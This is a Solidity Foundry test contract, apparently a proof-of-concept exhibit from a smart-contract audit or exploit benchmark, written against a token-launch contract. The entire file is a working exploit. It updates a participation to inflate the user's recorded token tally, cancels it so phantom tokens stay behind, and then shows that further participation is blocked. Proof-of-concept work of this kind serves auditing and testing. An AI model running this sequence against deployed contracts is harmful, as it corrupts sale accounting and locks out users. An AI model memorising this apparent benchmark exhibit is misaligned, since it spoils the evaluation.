// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L11_r3 is ExhibitHarness {
    bytes32 internal constant GROUP_ID = keccak256("exploit-group");
    bytes32 internal constant USER_ID = keccak256("attacker-user");
    bytes32 internal constant PART_ID_1 = keccak256("part-1");
    bytes32 internal constant PART_ID_2 = keccak256("part-2");
    bytes32 internal constant PART_ID_3 = keccak256("part-3");

    uint256 internal constant PRICE_BPS = 2e18;
    uint256 internal constant TOKEN_AMOUNT_1 = 1000e18;
    uint256 internal constant TOKEN_AMOUNT_2 = 1500e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        _fundAttacker(attacker);
        _createGroup();

        _participate(attacker, PART_ID_1, TOKEN_AMOUNT_1);
        _updateParticipation(attacker, PART_ID_1, PART_ID_2, TOKEN_AMOUNT_2);

        uint256 inflated = launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID);
        assertEq(inflated, 2000e18, "userTokens should be inflated by currency delta");

        _cancelParticipation(attacker, PART_ID_2);

        uint256 residual = launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID);
        assertEq(residual, 500e18, "phantom userTokens should remain after cancel");

        _expectFreshParticipationReverts(attacker, PART_ID_3, TOKEN_AMOUNT_1);
    }

    function _fundAttacker(address attacker) private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 5000e18);
    }

    function _createGroup() private {
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });

        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: PRICE_BPS,
            isEnabled: true
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(address attacker, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateParticipation(address attacker, bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function _cancelParticipation(address attacker, bytes32 partId) private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.cancelParticipation(req, sig);
    }

    function _expectFreshParticipationReverts(address attacker, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.expectRevert(
            abi.encodeWithSelector(Launch.MaxUserParticipationsReached.selector, GROUP_ID, USER_ID)
        );
        vm.prank(attacker);
        launch.participate(req, sig);
    }
}
